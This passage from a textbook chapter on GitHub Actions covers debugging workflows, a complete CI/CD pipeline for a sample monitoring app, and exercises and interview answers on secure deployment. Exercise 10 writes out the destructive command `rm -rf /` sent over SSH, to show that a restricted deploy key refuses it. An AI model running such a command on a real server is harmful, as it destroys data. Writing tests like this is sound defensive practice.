> **Common mistake:** Chasing speed by caching `node_modules`, skipping `npm ci` or turning off tests on PRs. The pipeline becomes fast and untrustworthy. Remove waste and parallelise; never remove the checks that make a green tick mean something.

> **In one line:** Measure the critical path, then cancel stale runs, skip unrelated work, cache downloads and Docker layers, parallelise and shard, and pay for bigger runners only where builds are genuinely heavy.

## 34.30 Debugging failing workflows

Every pipeline fails sometimes. The skill is finding out **why** in minutes, not hours.

### A method

```text
1. Which job and step failed?         red step in the run, or
                                      gh run view --log-failed
2. Read the FIRST error, not the last  later errors are usually
                                      consequences
3. Can you reproduce it locally?      run the same command with the
                                      same versions and CI=true
4. Is it the code, the environment,   compare with the last green run:
   or the pipeline?                    lock file, runner image, action
                                      versions, secrets
5. Is it flaky?                       re-run once; if it passes,
                                      open an issue, do not ignore it
```

### Better logs

Workflow commands, printed from any `run:` step, shape the log and the PR:

```bash
echo "::group::Installed versions"          # collapsible section in the log
node --version; npm --version; npx prisma --version
echo "::endgroup::"

echo "::notice::Using cached build"
echo "::warning file=apps/api/src/app.module.ts,line=12::Deprecated config option"
echo "::error file=apps/api/prisma/schema.prisma,line=40::Missing @@index on donorId"
```

`::error` and `::warning` with `file` and `line` become **annotations** shown on the run's summary and on the matching line in the PR's "Files changed" tab.

For more detail from the runner and from actions, turn on **debug logging**: click **Re-run jobs → Enable debug logging**, or set a repository variable or secret `ACTIONS_STEP_DEBUG` to `true` (step logs) and `ACTIONS_RUNNER_DEBUG` to `true` (runner diagnostic logs). Turn them off afterwards; debug logs are long.

### Catch mistakes before pushing

**actionlint** checks workflow files for YAML errors, unknown keys, wrong expression syntax, undefined `needs` and `steps` references, invalid cron strings, and runs **shellcheck** on `run:` scripts.

```bash
# macOS: brew install actionlint · or download a release binary
actionlint                                    # checks .github/workflows/*.yml
```

```text
.github/workflows/api.yml:58:24: property "unit" is not defined in object type
{ver: {...}} [expression]
   |
58 |   if: steps.unit.outcome == 'failure'
   |       ^~~~~~~~~~~~~~~~~~
```

Run it in CI too, so a broken workflow file is caught on the PR that introduces it (cache the binary as shown in section 34.11). The open-source tool **act** runs workflows locally in Docker containers; it is handy for quick iteration on shell steps, but its images differ from GitHub's runners, so treat a local pass as a hint, not proof.

### Common failures and their fixes

| Symptom | Usual cause | Fix |
|---|---|---|
| Workflow does not run at all | File not in `.github/workflows/`, YAML error, `paths`/`branches` filter, `[skip ci]` | Check the Actions tab for a red "invalid workflow" entry; run actionlint |
| `npm ci` fails: lock file out of sync | `package.json` changed without `npm install` | Run `npm install` locally, commit `package-lock.json` |
| Works locally, fails in CI | Different Node/Flutter/Python version, missing env var, case-sensitive file names on Linux | Read versions from `.nvmrc`/`pubspec.yaml`; print versions in a `::group::` |
| `ECONNREFUSED` to a database | Service not healthy yet, or wrong port mapping | Health-check `options`; use the mapped port (`localhost:5433`) |
| `Resource not accessible by integration` (HTTP 403) | `GITHUB_TOKEN` lacks a permission | Add the permission to the job's `permissions:` |
| Secret is empty | Fork PR, Dependabot PR, wrong environment, typo in the name | Check the trigger, `environment:` and `gh secret list` |
| Required check "waiting for status" | Workflow skipped by `paths`, or job renamed | Gate job (34.26); update the ruleset |
| Job killed after a long time | Hung test or open handle; no `timeout-minutes` | Set timeouts; Jest `--detectOpenHandles` locally |
| Passes on re-run | Flaky test: timing, shared state, test order, real network | Quarantine and fix; never keep "re-run until green" as a habit |
| `exec format error` on the server | Image built for the wrong CPU architecture | Set `platforms: linux/amd64` (Chapter 33) |

> **Difference:** **re-run failed jobs vs re-run all jobs.** **Re-run failed jobs** repeats only the red jobs and the jobs that depend on them, reusing the successful results: fast for a flaky step or a network blip. **Re-run all jobs** repeats everything from the same commit: use it after changing a secret or variable that earlier jobs used. Neither picks up new commits; for that, push again.

> **Warning:** Be careful with actions that open an interactive SSH session into a runner for debugging, and never use them in workflows that hold secrets or run on public PRs. Anyone who connects can read the environment. If you must, limit access to your own GitHub account's keys and remove the step immediately after.

> **Common mistake:** Adding `continue-on-error: true` or `|| true` to make a red step green. The pipeline turns green while the problem stays, and soon nobody trusts the tick. If a check is not useful, delete it; if it is useful, fix what it found.

> **In one line:** Find the first error in the failing step, reproduce it locally with the same versions, use groups, annotations and debug logging to see more, run actionlint before pushing, and fix flaky tests instead of re-running them.

> **Looking ahead:** CI providers and coding assistants have started to explain failing jobs and suggest fixes straight from the logs, and some agents can push a fix commit to the pull request. Expect much of the routine work in this section, finding the first error and matching it to a known cause, to be automated. The judgement will stay with you: whether the fix is right, whether a test is flaky or catching a real bug, and whether a change to a workflow file is safe. What to learn now: practise the debugging method by hand, so you can check an automated suggestion instead of simply trusting it.

## 34.31 Putting it all together: the NOX pipeline end to end

NOX is a nationwide live monitoring app: a NestJS API with PostgreSQL, Redis and Socket.IO, a Next.js operator dashboard, and a Flutter app on every tracked device. This section walks through its complete pipeline, using every piece of the chapter.

### The repository

```text
nox/
├── apps/
│   ├── api/                  # NestJS + Prisma 7 + Socket.IO, Dockerfile
│   ├── dashboard/            # Next.js operator dashboard (Vercel)
│   └── mobile/               # Flutter tracking app
├── .github/
│   ├── actions/setup-project/action.yml    # 34.24
│   ├── workflows/
│   │   ├── ci.yml            # PRs + main: all checks, gate job
│   │   ├── deploy.yml        # main: image → staging → production
│   │   ├── deploy-env.yml    # reusable: SSH deploy to one environment
│   │   ├── release.yml       # release-please + mobile release build
│   │   ├── codeql.yml        # 34.28
│   │   ├── dependency-review.yml
│   │   └── dependabot-auto-merge.yml
│   ├── dependabot.yml
│   └── CODEOWNERS
└── .nvmrc
```

### The flow

```text
 developer pushes branch, opens PR
        │
        ▼
 ci.yml ─────────────────────────────────────────────────────┐
 │ changes ─► api checks (Postgres + Redis services, 34.17)   │
 │         ─► dashboard checks + Vercel preview (34.16, 34.21)│
 │         ─► mobile analyze/test + debug APK (34.18)         │
 │         ─► migration guard (34.23)                         │
 │ codeql, dependency review (34.28)                          │
 │ ci-ok gate ◄── required check in the ruleset (34.26)       │
 └───────────────────────────┬─────────────────────────────────┘
                             │ approved + green → merge to main
                             ▼
 deploy.yml
   image: test stage, push sha-<commit>, attest (34.20)
        │
        ▼
   staging (reusable deploy-env.yml): backup, migrate, up --wait,
   smoke test (34.22, 34.23)
        │
        ▼
   production: waits for approval in the "production"
   environment, then the same steps with production secrets
        │
        ▼
 release.yml: release-please PR → tag v1.6.0 → GitHub Release
```

### `ci.yml`: one workflow, a gate, and path-aware jobs

```yaml
# .github/workflows/ci.yml
name: CI

on:
  pull_request:
  merge_group:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

defaults:
  run:
    shell: bash

jobs:
  changes:
    runs-on: ubuntu-latest
    outputs:
      api: ${{ steps.diff.outputs.api }}
      dashboard: ${{ steps.diff.outputs.dashboard }}
      mobile: ${{ steps.diff.outputs.mobile }}
    steps:
      - uses: actions/checkout@v7
        with:
          fetch-depth: 0
          persist-credentials: false
      - id: diff
        env:
          # PRs compare with the base branch; other events check everything
          BASE: ${{ github.event.pull_request.base.sha }}
        run: |
          if [ -z "$BASE" ]; then
            for app in api dashboard mobile; do echo "$app=true" >> "$GITHUB_OUTPUT"; done
            exit 0
          fi
          changed="$(git diff --name-only "$BASE" HEAD)"
          for app in api dashboard mobile; do
            if grep -q -E "^(apps/$app/|\.github/)" <<< "$changed"; then
              echo "$app=true" >> "$GITHUB_OUTPUT"
            else
              echo "$app=false" >> "$GITHUB_OUTPUT"
            fi
          done

  api:
    name: API checks
    needs: changes
    if: needs.changes.outputs.api == 'true'
    runs-on: ubuntu-latest
    timeout-minutes: 20
    services:
      postgres:
        image: postgres:17
        env: { POSTGRES_USER: test, POSTGRES_PASSWORD: test, POSTGRES_DB: nox_test }
        ports: ['5433:5432']
        options: >-
          --health-cmd "pg_isready -U test -d nox_test"
          --health-interval 5s --health-timeout 5s --health-retries 10
      redis:
        image: redis:7-alpine
        ports: ['6380:6379']
        options: >-
          --health-cmd "redis-cli ping"
          --health-interval 5s --health-timeout 3s --health-retries 10
    env:
      DATABASE_URL: postgresql://test:test@localhost:5433/nox_test
      REDIS_URL: redis://localhost:6380
      NODE_ENV: test
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: ./.github/actions/setup-project
        with:
          working-directory: apps/api
      - working-directory: apps/api
        run: |
          npx prisma validate
          npm run lint
          npx tsc --noEmit
          npm run test -- --ci
          npx prisma migrate deploy
          npm run test:e2e -- --ci
          npm run build

  dashboard:
    name: Dashboard checks
    needs: changes
    if: needs.changes.outputs.dashboard == 'true'
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: ./.github/actions/setup-project
        with:
          working-directory: apps/dashboard
      - working-directory: apps/dashboard
        env:
          NEXT_TELEMETRY_DISABLED: 1
        run: npm run lint && npm run typecheck && npm test && npm run build

  mobile:
    name: Mobile checks
    needs: changes
    if: needs.changes.outputs.mobile == 'true'
    runs-on: ubuntu-latest
    timeout-minutes: 15
    defaults:
      run:
        working-directory: apps/mobile
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: subosito/flutter-action@v2
        with:
          flutter-version-file: apps/mobile/pubspec.yaml
          cache: true
          pub-cache: true
      - run: flutter pub get --enforce-lockfile
      - run: dart format --output=none --set-exit-if-changed lib test
      - run: flutter analyze
      - run: flutter test

  ci-ok:
    name: CI passed
    if: always()
    needs: [changes, api, dashboard, mobile]
    runs-on: ubuntu-latest
    steps:
      - if: contains(needs.*.result, 'failure') || contains(needs.*.result, 'cancelled')
        run: exit 1
      - run: echo "All relevant checks passed"
```

The `changes` job decides which apps a PR touched; the gate `ci-ok` is the only required check, so a docs-only PR finishes in seconds and still merges. For `merge_group` and `push` events, `BASE` is empty and everything runs, so `main` is always fully tested.

### `deploy.yml`: build once, promote the same image

```yaml
# .github/workflows/deploy.yml
name: Deploy

on:
  push:
    branches: [main]
    paths: ['apps/api/**']
  workflow_dispatch:
    inputs:
      tag:
        description: Existing image tag to deploy (rollback), e.g. sha-<full sha>
        required: false

permissions:
  contents: read

jobs:
  image:
    if: github.event_name == 'push' || inputs.tag == ''
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
      id-token: write
      attestations: write
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: docker/setup-buildx-action@v4
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: meta
        uses: docker/metadata-action@v6
        with:
          images: ghcr.io/willaye/nox-api
          tags: |
            type=sha,format=long
            type=ref,event=branch
      - id: push
        uses: docker/build-push-action@v7
        with:
          context: apps/api
          target: runtime
          platforms: linux/amd64
          push: true
          tags: ${{ steps.meta.outputs.tags }}
          labels: ${{ steps.meta.outputs.labels }}
          cache-from: type=gha,scope=nox-api
          cache-to: type=gha,scope=nox-api,mode=max
      - uses: actions/attest-build-provenance@v4
        with:
          subject-name: ghcr.io/willaye/nox-api
          subject-digest: ${{ steps.push.outputs.digest }}
          push-to-registry: true

  staging:
    needs: image
    # run after a successful build, or directly for a rollback (image skipped)
    if: ${{ !cancelled() && needs.image.result != 'failure' }}
    uses: ./.github/workflows/deploy-env.yml
    with:
      environment: staging
      tag: ${{ inputs.tag || format('sha-{0}', github.sha) }}
    secrets: inherit

  production:
    needs: staging
    # a skipped "image" job would otherwise skip this job too
    if: ${{ !cancelled() && needs.staging.result == 'success' }}
    uses: ./.github/workflows/deploy-env.yml
    with:
      environment: production          # required reviewers: you and your co-founder
      tag: ${{ inputs.tag || format('sha-{0}', github.sha) }}
    secrets: inherit
```

`deploy-env.yml` is the reusable workflow from section 34.24 with the SSH steps of section 34.22 and a final smoke test. Its `deploy.sh` on each server takes a backup, runs `prisma migrate deploy` from the new image and starts it with `up -d --wait`. Both environments use the **same image**, so production runs exactly what staging tested.

### What protects what

| Risk | Protection in the NOX pipeline |
|---|---|
| Broken code reaches `main` | Ruleset: PR, one approval, required `CI passed` |
| Schema change without migration | `migrate diff --exit-code` and `migrate deploy` in the API job (34.17) |
| Destructive migration | Migration guard plus review label (34.23); backup before migrate |
| Two deploys at once | `concurrency: deploy-<environment>`, `cancel-in-progress: false` |
| Unreviewed change to production | `production` environment: required reviewers, `main` only |
| Stolen CI key | Deploy user, `command=` restriction, tag validation, pinned host key |
| Compromised action | Major tags for official actions, SHA pins or lockfile for others (34.9) |
| Vulnerable dependency | Dependabot, dependency review, CodeQL (34.27, 34.28) |
| Bad release | Rollback with `workflow_dispatch` and an old `sha-` tag in under a minute |

> **Real-world example:** On a typical day, you open a PR adding "geofence exit" alerts to NOX. In four minutes, CI shows API and dashboard checks green, the mobile job skipped (no Flutter changes), and the dashboard preview URL as a PR comment. Your co-founder approves, the PR merges, the image is pushed as `sha-<commit>`, staging updates with the new migration, and the production job waits with a yellow "Review required" badge. After a quick check on staging, she approves, production updates in ninety seconds, and release-please adds "geofence exit alerts" to the next release PR.

> **In one line:** A complete pipeline checks only what changed but always reports one gate, builds one attested image per commit, promotes that same image from staging to an approved production with safe migrations, and keeps rollback a single button press.

## GitHub Actions cheat sheet

| Task | Snippet or command |
|---|---|
| Run on PRs and pushes to `main` | `on: { pull_request: {}, push: { branches: [main] } }` |
| Manual button with inputs | `on: workflow_dispatch: inputs: ...` · `gh workflow run x.yml -f k=v` |
| Read-only token by default | `permissions: { contents: read }` |
| Cancel stale PR runs | `concurrency: { group: ci-${{ github.ref }}, cancel-in-progress: true }` |
| Order jobs | `needs: [lint, test]` |
| Only on `main` | `if: github.ref == 'refs/heads/main'` |
| Node with npm cache | `actions/setup-node@v7` with `node-version-file: .nvmrc`, `cache: npm` |
| Step output | `echo "k=v" >> "$GITHUB_OUTPUT"` → `steps.<id>.outputs.k` |
| Job output | `outputs: { k: ${{ steps.x.outputs.k }} }` → `needs.<job>.outputs.k` |
| Safe user input | `env: { TITLE: ${{ github.event.pull_request.title }} }` then `"$TITLE"` |
| Upload a report even on failure | `if: ${{ !cancelled() }}` + `actions/upload-artifact@v7` |
| PostgreSQL for tests | `services: postgres: image: postgres:17` + `--health-cmd` |
| Push to GHCR | `packages: write` + `docker/login-action@v4` + `docker/build-push-action@v7` |
| Protected deploy | `environment: production` + required reviewers |
| Never cancel a deploy | `concurrency: { group: deploy-prod, cancel-in-progress: false }` |
| Shard tests | `matrix: { shard: [1,2,3,4] }` + `--shard=${{ matrix.shard }}/4` |
| Failed logs | `gh run view --log-failed` · `gh run rerun --failed` |
| Lint workflows | `actionlint` |
| Debug logging | Variable `ACTIONS_STEP_DEBUG=true`, or "Enable debug logging" on re-run |

## Chapter summary

- **CI/CD** solved integration hell. **Continuous integration** builds and tests every change; **continuous delivery** keeps every green change deployable with a human approving production; **continuous deployment** releases without the human.
- A pipeline runs the project's own commands from cheapest to most expensive: checkout, setup, install, format, lint, type-check, unit tests, integration tests, build, package, deploy, verify. **Build once**, deploy the same artifact everywhere.
- GitHub Actions runs **workflows** (YAML in `.github/workflows/`) when **events** happen. Each **job** runs on a fresh **runner**; **steps** inside a job run in order and are either `run:` commands or `uses:` **actions**.
- YAML is indentation with spaces; quote versions, cron strings and anything with special characters; use `|` for scripts and `>` for long commands.
- Triggers: `push`, `pull_request`, `workflow_dispatch`, `schedule`, `release`, `workflow_call`, `merge_group`. Avoid `pull_request_target` with untrusted code.
- `${{ }}` expressions read contexts; steps share data through `$GITHUB_OUTPUT` and `$GITHUB_ENV`, jobs through `outputs` and `needs`. Pass user-controlled values through `env:` to prevent script injection.
- Use official actions at current major versions, pin third-party actions to SHAs or use a **workflow lockfile**, and let Dependabot update them.
- **Matrices** test several configurations, **caches** reuse downloads, **artifacts** carry results between jobs and to people.
- **Secrets** are encrypted and masked, **variables** are plain settings, **environments** add per-target secrets and approvals, `GITHUB_TOKEN` is short-lived and limited by `permissions:`, and **OIDC** replaces stored cloud keys.
- **Concurrency groups** cancel stale checks but queue deploys without cancelling them.
- Complete workflows: Next.js (format, lint, types, tests, build, Playwright), NestJS with PostgreSQL and Redis **service containers** and Prisma 7 migration checks, Flutter (analyze, test, APK, signed AAB), FastAPI with uv and pytest and a mocked OpenAI client.
- Docker images go to **GHCR** with SHA tags, layer caching and **build provenance**; deploys use the tag or digest that passed the tests.
- Deploy to **Vercel** with `vercel pull`, `build` and `deploy --prebuilt`, to **Railway** with its Git integration or `railway up`, and to a **VPS** over SSH with a restricted deploy key and a pinned host key. **Preview deployments** give each PR its own URL and low-privilege data.
- Run `prisma migrate deploy` once per deploy, after a backup and before the new code, and use **expand and contract** so every release can be rolled back.
- **Composite actions** share steps; **reusable workflows** share jobs.
- Version with **SemVer** and conventional commits; **release-please** opens release PRs and creates tags and GitHub Releases.
- Protect `main` with a **ruleset**: pull requests, approvals, a required **gate** check, no force pushes; add `merge_group` for merge queues.
- **Dependabot** proposes grouped, scheduled updates and security fixes; **CodeQL**, **dependency review** and **secret scanning with push protection** cover code, dependencies and credentials.
- Speed up by measuring, cancelling and skipping, caching, parallelising and sharding. Debug by reading the first error, reproducing locally, using annotations and debug logs, and running **actionlint**.

## Key terms

| Term | Simple meaning |
|---|---|
| Continuous integration (CI) | Building and testing every change automatically, merging small changes often |
| Continuous delivery | Every green change is deployable; a human approves production |
| Continuous deployment | Every green change goes to production automatically |
| Pipeline | The ordered automatic steps from commit to running app |
| Workflow | One automated process, defined in a YAML file in `.github/workflows/` |
| Event (trigger) | What starts a workflow: a push, a PR, a schedule, a button |
| Job | A group of steps that runs on one runner |
| Step | One command or action inside a job |
| Runner | The machine that runs a job, GitHub-hosted or self-hosted |
| Action | A packaged, reusable step used with `uses:` |
| Expression | A `${{ ... }}` value evaluated by GitHub before a step runs |
| Context | An object such as `github`, `secrets` or `needs` that expressions read |
| Matrix | Running one job definition for many combinations of values |
| Cache | Saved files reused by later runs to avoid downloads |
| Artifact | Files a run uploads for later jobs or for download |
| Secret | An encrypted, masked value such as a token or password |
| Configuration variable | A plain, non-secret setting in GitHub (`vars.X`) |
| Environment | A named deploy target with its own secrets and protection rules |
| `GITHUB_TOKEN` | A short-lived token for the current repository, created per job |
| OIDC | Short-lived identity tokens that replace stored cloud keys |
| Concurrency group | A name that allows one running and one pending run at a time |
| Service container | A container (such as PostgreSQL) started next to a job |
| GHCR | GitHub Container Registry, `ghcr.io` |
| Image digest | The `sha256:` hash that identifies exact image content |
| Build provenance (attestation) | A signed record of how and where an artifact was built |
| Preview deployment | A temporary deployment of one pull request at its own URL |
| Expand and contract | Splitting a breaking schema change into backward-compatible steps |
| Composite action | A reusable list of steps defined in an `action.yml` |
| Reusable workflow | A workflow with `on: workflow_call` that other workflows run as a job |
| Semantic versioning | `MAJOR.MINOR.PATCH` numbers that signal the kind of change |
| Conventional Commits | Commit messages like `feat:` and `fix:` that tools can read |
| Ruleset | A set of rules GitHub enforces on branches or tags |
| Required status check | A named check that must pass before a PR can merge |
| Merge queue | A queue that tests and merges approved PRs in order |
| Dependabot | GitHub's bot that opens PRs to update dependencies |
| CodeQL | GitHub's static analysis engine for security bugs |
| Push protection | Rejects pushes that contain recognised secrets |
| Sharding | Splitting one test suite across several parallel runners |
| Flaky test | A test that passes and fails without any code change |
| actionlint | A linter for GitHub Actions workflow files |

## Exercises

1. Add the workflow from section 34.5 to your portfolio repository with a `.nvmrc` file. Open a pull request, break a lint rule on purpose, and find the failing line using only `gh run view --log-failed`.
2. Convert a workflow file to JSON with the Python one-liner from section 34.4. Then write `python-version: 3.10` without quotes, convert again, and explain the value you see.
3. Add a `workflow_dispatch` trigger with a `choice` input called `environment` to any workflow. Run it from the GitHub CLI and print the input value in the step summary with `$GITHUB_STEP_SUMMARY`.
4. Write a job that computes the version from `package.json` in one step, exposes it as a job output, and prints it in a second job that `needs` the first.
5. Add `concurrency` with `cancel-in-progress` for pull requests to your CI workflow. Push three commits quickly and confirm in the Actions tab that the first two runs were cancelled.
6. Write the NestJS workflow from section 34.17 for a small API with one Prisma model. Change `schema.prisma` without creating a migration, push, and confirm the `migrate diff --exit-code` step fails with your annotation.
7. Add a Playwright e2e job that uploads its HTML report with `if: ${{ !cancelled() }}`. Make one test fail, download the report artifact and open the trace of the failed test.
8. Build and push a Docker image of your API to GHCR with SHA and branch tags. Verify its provenance with `gh attestation verify`, and inspect its tags with `docker buildx imagetools inspect`.
9. Set up a `staging` and a `production` environment. Add required reviewers to `production`, deploy a "hello" job to both, and show that a job on a feature branch cannot use the production environment.
10. Prepare a test VPS (or a local VM) with a `deploy` user, a key restricted with `command=` and the `deploy.sh` script from section 34.22. Show that `ssh deploy@host "rm -rf /"` is refused and `ssh deploy@host sha-<hex>` deploys.
11. Create a `.github/dependabot.yml` for npm and GitHub Actions with groups. When the first PRs arrive, set up the auto-merge workflow for patch updates and watch one merge itself after CI passes.
12. Turn on CodeQL default setup and dependency review. Open a PR that adds an old version of a package with a known high-severity vulnerability and confirm the dependency review job blocks it.
13. Create a ruleset for `main` requiring a single gate job called `CI passed`. Open a docs-only PR and a code PR, and show that both can merge only after the gate reports.
14. Take your slowest workflow, record its duration, then apply three techniques from section 34.29 (for example caching, parallel jobs and sharding). Record the new duration and explain which change saved the most time and why.

## Interview questions

> **Interview:** What is the difference between continuous integration, continuous delivery and continuous deployment?

Continuous integration means developers merge small changes into the main branch often, and every push and pull request is built and tested automatically, so integration problems appear within minutes instead of on a big merge day. Continuous delivery adds automatic packaging and deployment to staging, keeping every green commit on `main` releasable; a person still decides when production is updated, usually with an approval or a tag. Continuous deployment removes that last human step, so every change that passes the pipeline goes to production automatically. Continuous deployment needs strong automated tests, monitoring and fast rollback, so many teams practise continuous delivery and move towards continuous deployment as their confidence grows.

> **Interview:** Explain workflows, jobs, steps, runners and actions in GitHub Actions.

A workflow is one automated process, defined in a YAML file in `.github/workflows/`, and it starts when one of its events happens, such as a pull request or a schedule. A workflow contains jobs; each job runs on its own fresh runner, which is the virtual machine (GitHub-hosted or self-hosted) that executes it, so jobs run in parallel unless ordered with `needs` and share no files unless they use artifacts. Inside a job, steps run in order on the same machine and share its file system. Each step is either a shell command with `run:` or an action with `uses:`, and an action is a packaged, reusable step, such as `actions/checkout`, with typed inputs and outputs.

> **Interview:** How do you keep secrets safe in a CI pipeline?

I store them as GitHub secrets, never in YAML or code, and give each secret only to the step that needs it through `env:`, not to the whole workflow. Production secrets live in a protected environment that only `main` can use and that requires an approval. I set `permissions: contents: read` by default and add permissions per job, use `persist-credentials: false` on checkout, and prefer OIDC to long-lived cloud keys. I never run untrusted pull request code in a privileged context such as `pull_request_target`, I pass user-controlled values such as PR titles through environment variables to avoid script injection, and I pin third-party actions to commit SHAs or a lockfile, because any action in a job can read the secrets that job sees. Masking in logs is only a safety net.

> **Interview:** What is the difference between a cache and an artifact?

A cache speeds up future runs by saving and restoring files such as the npm or pub download folders, keyed by a hash of the lock file. It may be missing or evicted at any time, so the job must still work without it, and it is shared across runs according to branch scope. An artifact stores the results of one run, such as a `dist/` folder, a test report or an APK, so later jobs in the same run and people can download them until the retention period ends. In short, caches are an optimisation for inputs and artifacts are the outputs of the run.

> **Interview:** How would you run database migrations safely in a deployment pipeline?

First I make sure migrations are tested in CI: every pull request applies all migrations to an empty PostgreSQL service container and fails if the schema changed without a migration. In the deploy, migrations run once, from one place, with `prisma migrate deploy`, inside a concurrency group so two deploys cannot migrate at the same time, after a backup, and before the new code starts. I never run them in the container's start command, because replicas would race. Because the old code runs against the new schema for a while, and after any rollback, each migration must be backward compatible, so breaking changes such as renames use expand and contract across several releases, and destructive SQL needs an explicit human review.

> **Interview:** A required check on a pull request says "Expected — waiting for status to be reported". What is happening and how do you fix it?

The branch ruleset requires a check with a certain name, but no workflow run has reported a check with that name for the PR's latest commit. The usual causes are a `paths` filter that skipped the whole workflow because the PR only changed unrelated files, a job that was renamed or whose matrix values changed so its check name changed, or a workflow that does not listen to the right event, such as `merge_group` when a merge queue is used. The fix is to keep the workflow always running, skip individual jobs with `if:` conditions, and require a single gate job that runs with `if: always()` and fails only when a needed job failed or was cancelled.

> **Interview:** How do you deploy a Docker image to a VPS from GitHub Actions securely?

The workflow builds and tests the image once, pushes it to a registry such as GHCR with a commit SHA tag, and records the digest. A deploy job in a protected `production` environment then connects over SSH using a dedicated key for a non-root deploy user that is in the `docker` group, with the server's host key pinned in `known_hosts` rather than disabling host key checking. On the server, the key is restricted with `command=` in `authorized_keys` to one deploy script that validates the requested tag with a strict regular expression, takes a backup, runs migrations, pulls the image and starts it with `docker compose up -d --wait` so the health check must pass. A concurrency group prevents parallel deploys, and rollback is deploying the previous SHA tag.

> **Interview:** Why should you pin third-party actions to a commit SHA?

A tag such as `@v1` is only a movable pointer in someone else's repository. If the maintainer's account or repository is compromised, the attacker can move the tag to malicious code, and every workflow using that tag runs it on the next trigger, with access to the job's token and secrets. This happened in 2025 with `tj-actions/changed-files`, whose tags were repointed to code that dumped secrets into logs. A full 40-character commit SHA cannot be changed, so the code you reviewed is the code that runs. I add the version in a comment so Dependabot can propose updates, or I use a workflow lockfile, which records exact commits for the whole tree of actions while the YAML keeps readable tags.

> **Interview:** Your CI pipeline takes 25 minutes. How would you make it faster?

I start by measuring which jobs and steps are on the critical path, because speeding up anything else changes nothing. Then I remove waste: cancel outdated runs with concurrency groups, skip jobs for apps a PR did not touch while keeping a gate check, avoid unnecessary matrix combinations, keep shallow clones, and install only the browsers and tools I need. Next I reuse work by caching package downloads and Docker layers and by building once and passing the artifact or image to later jobs. Then I parallelise independent checks into separate jobs and shard long test suites across several runners. Finally, for genuinely heavy builds such as Android or multi-platform Docker images, I consider larger or ARM runners. I never speed things up by removing meaningful checks, because a fast pipeline that cannot be trusted is worse than a slow one.
